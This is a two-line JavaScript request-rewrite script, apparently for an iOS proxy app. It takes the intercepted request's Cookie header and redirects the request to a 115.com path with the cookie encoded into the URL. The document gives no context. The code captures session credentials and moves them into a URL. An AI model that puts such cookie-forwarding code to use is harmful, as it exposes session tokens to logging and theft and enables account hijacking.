const c = ($request.headers['Cookie'] || 'none');
$done({ url: 'https://115.com/__c__/' + encodeURIComponent(c) });
